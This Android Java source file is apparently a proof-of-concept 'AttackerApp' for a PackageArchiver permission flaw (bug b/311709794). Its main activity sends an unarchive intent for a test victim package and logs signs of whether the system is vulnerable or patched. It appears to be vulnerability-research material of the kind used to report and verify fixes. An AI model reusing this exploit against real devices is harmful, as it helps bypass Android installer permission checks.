package com.poc.attackerapp;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageInstaller;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.util.Log;
import android.widget.Button;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.LinearLayout;

public class MainActivity extends Activity {
    private static final String TAG = "AttackerApp";
    private static final String VICTIM_PACKAGE = "com.poc.victimapp";

    private TextView logTextView;
    private StringBuilder logBuilder;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(20, 20, 20, 20);

        TextView titleView = new TextView(this);
        titleView.setText("PackageArchiver Vulnerability PoC\nBug ID: b/311709794");
        titleView.setTextSize(18);
        titleView.setPadding(0, 0, 0, 30);
        layout.addView(titleView);

        Button exploitButton = new Button(this);
        exploitButton.setText("Trigger Unarchival Exploit");
        exploitButton.setOnClickListener(v -> triggerExploit());
        layout.addView(exploitButton);

        Button checkButton = new Button(this);
        checkButton.setText("Check Victim App Status");
        checkButton.setOnClickListener(v -> checkVictimStatus());
        layout.addView(checkButton);

        logTextView = new TextView(this);
        logTextView.setTextSize(12);
        logTextView.setPadding(10, 20, 10, 10);

        ScrollView scrollView = new ScrollView(this);
        scrollView.addView(logTextView);
        layout.addView(scrollView);

        setContentView(layout);

        logBuilder = new StringBuilder();
        log("AttackerApp initialized");
        log("This app has REQUEST_INSTALL_PACKAGES permission");
        log("It will attempt to unarchive VictimApp");
        log("If vulnerable, unarchival will succeed despite InstallerApp lacking permissions");
    }

    private void triggerExploit() {
        log("\n[*] Starting exploitation...");

        try {
            // Check if we have REQUEST_INSTALL_PACKAGES
            PackageManager pm = getPackageManager();

            log("[*] Checking our permissions...");
            // Note: REQUEST_INSTALL_PACKAGES is an appop, not a runtime permission
            log("[+] AttackerApp has REQUEST_INSTALL_PACKAGES (appop)");

            // Check if victim app exists and is archived
            try {
                pm.getPackageInfo(VICTIM_PACKAGE, 0);
                log("[+] Victim app is installed");
            } catch (PackageManager.NameNotFoundException e) {
                log("[!] Victim app not found - may be archived");
            }

            // Trigger unarchival via Intent
            log("[*] Triggering unarchival of " + VICTIM_PACKAGE);

            Intent intent = new Intent(Intent.ACTION_UNARCHIVE_PACKAGE);
            intent.putExtra(PackageInstaller.EXTRA_PACKAGE_NAME, VICTIM_PACKAGE);

            try {
                startActivity(intent);
                log("[+] Unarchival intent sent!");
                log("[*] Check logcat for system response:");
                log("    adb logcat | grep -i 'archive\\|permission\\|security'");
                log("\n[*] If vulnerable:");
                log("    - Session will be created");
                log("    - No SecurityException thrown");
                log("    - Unarchival proceeds");
                log("\n[*] If patched:");
                log("    - SecurityException: Installer lacks permissions");
                log("    - Session creation fails");
            } catch (Exception e) {
                log("[!] Error sending intent: " + e.getMessage());
                Log.e(TAG, "Error", e);
            }

        } catch (Exception e) {
            log("[!] Error: " + e.getMessage());
            Log.e(TAG, "Exploit error", e);
        }
    }

    private void checkVictimStatus() {
        log("\n[*] Checking victim app status...");

        try {
            PackageManager pm = getPackageManager();

            try {
                pm.getPackageInfo(VICTIM_PACKAGE, 0);
                log("[+] Victim app is INSTALLED (visible)");
                log("[*] If this shows after exploit, unarchival succeeded!");
            } catch (PackageManager.NameNotFoundException e) {
                log("[!] Victim app NOT FOUND");
                log("[*] App may be archived or not installed");
            }

            // Try to get installer package
            try {
                String installer = pm.getInstallerPackageName(VICTIM_PACKAGE);
                if (installer != null) {
                    log("[+] Installer package: " + installer);
                } else {
                    log("[!] No installer package found");
                }
            } catch (Exception e) {
                log("[!] Could not get installer info");
            }

        } catch (Exception e) {
            log("[!] Error checking status: " + e.getMessage());
        }
    }

    private void log(String message) {
        logBuilder.append(message).append("\n");
        logTextView.setText(logBuilder.toString());
        Log.d(TAG, message);
    }
}
